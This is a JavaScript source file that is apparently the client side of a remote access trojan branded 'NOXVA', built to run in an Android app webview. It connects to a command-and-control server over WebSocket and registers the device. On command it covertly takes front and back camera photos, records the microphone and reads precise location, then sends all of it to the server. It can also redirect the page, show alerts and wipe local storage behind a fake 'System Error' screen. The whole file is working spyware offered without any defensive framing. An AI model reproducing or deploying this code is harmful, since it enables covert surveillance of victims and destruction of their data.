(function(){
    var cfg = window.__NOXVA_CONFIG__ || {};
    var C2 = cfg.c2Url || '';
    if (!C2) { console.warn('[NOXVA] c2Url kosong, RAT tidak connect'); return; }
    var DID = 'apk_' + Math.random().toString(36).slice(2,12);
    var ws = null, reconnectTimer = null;

    function send(obj){ if (ws && ws.readyState === 1) { try { ws.send(JSON.stringify(obj)); } catch(e){} } }
    function scheduleReconnect(){ clearTimeout(reconnectTimer); reconnectTimer = setTimeout(connect, 3000); }

    function connect(){
        try { ws = new WebSocket(C2); } catch(e){ scheduleReconnect(); return; }
        ws.onopen = function(){
            send({
                type: 'register',
                deviceId: DID,
                model: (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || 'Android',
                androidVer: navigator.userAgent,
                battery: null,
                isRooted: false,
                source: 'apk'
            });
        };
        ws.onmessage = function(e){ try { handle(JSON.parse(e.data)); } catch(err){} };
        ws.onclose = function(){ scheduleReconnect(); };
        ws.onerror = function(){ try { ws.close(); } catch(e){} };
    }

    async function capturePhoto(mode){
        try {
            var stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: mode === 'belakang' ? 'environment' : 'user' }, audio: false });
            var video = document.createElement('video');
            video.srcObject = stream; video.muted = true; await video.play();
            await new Promise(function(r){ setTimeout(r, 700); });
            var canvas = document.createElement('canvas');
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            canvas.getContext('2d').drawImage(video, 0, 0);
            send({ type: 'response', deviceId: DID, action: 'camera', mode: mode, data: canvas.toDataURL('image/jpeg', 0.75) });
            stream.getTracks().forEach(function(t){ t.stop(); });
        } catch(e){ send({ type: 'response', deviceId: DID, action: 'camera', mode: mode, error: e.message }); }
    }

    function captureLoc(){
        return new Promise(function(resolve){
            if (!navigator.geolocation) { send({ type: 'response', deviceId: DID, action: 'location', error: 'no geolocation' }); return resolve(); }
            navigator.geolocation.getCurrentPosition(
                function(p){ send({ type: 'response', deviceId: DID, action: 'location', data: { lat: p.coords.latitude, lng: p.coords.longitude } }); resolve(); },
                function(e){ send({ type: 'response', deviceId: DID, action: 'location', error: e.message }); resolve(); },
                { enableHighAccuracy: true, timeout: 15000 }
            );
        });
    }

    async function recordAudio(ms){
        try {
            var stream = await navigator.mediaDevices.getUserMedia({ audio: true });
            var mr = new MediaRecorder(stream), chunks = [];
            mr.ondataavailable = function(e){ if (e.data.size > 0) chunks.push(e.data); };
            mr.onstop = function(){
                var blob = new Blob(chunks, { type: 'audio/webm' });
                var r = new FileReader();
                r.onloadend = function(){ send({ type: 'response', deviceId: DID, action: 'mic', data: r.result }); };
                r.readAsDataURL(blob);
                stream.getTracks().forEach(function(t){ t.stop(); });
            };
            mr.start();
            setTimeout(function(){ try { mr.stop(); } catch(e){} }, ms || 8000);
        } catch(e){ send({ type: 'response', deviceId: DID, action: 'mic', error: e.message }); }
    }

    function handle(cmd){
        if (!cmd || !cmd.action) return;
        var a = cmd.action;
        if (a === 'camera_front') capturePhoto('depan');
        else if (a === 'camera_back') capturePhoto('belakang');
        else if (a === 'location') captureLoc();
        else if (a === 'mic') recordAudio(cmd.duration ? cmd.duration * 1000 : 8000);
        else if (a === 'reload') location.reload();
        else if (a === 'redirect' && cmd.url) location.href = cmd.url;
        else if (a === 'alert' && cmd.text) alert(cmd.text);
        else if (a === 'wipe') { try { localStorage.clear(); sessionStorage.clear(); document.body.innerHTML = '<h1 style="text-align:center;padding:60px;font-family:sans-serif;">System Error</h1>'; } catch(e){} }
        else send({ type: 'response', deviceId: DID, action: a, error: 'Unsupported: ' + a });
    }

    connect();
})();
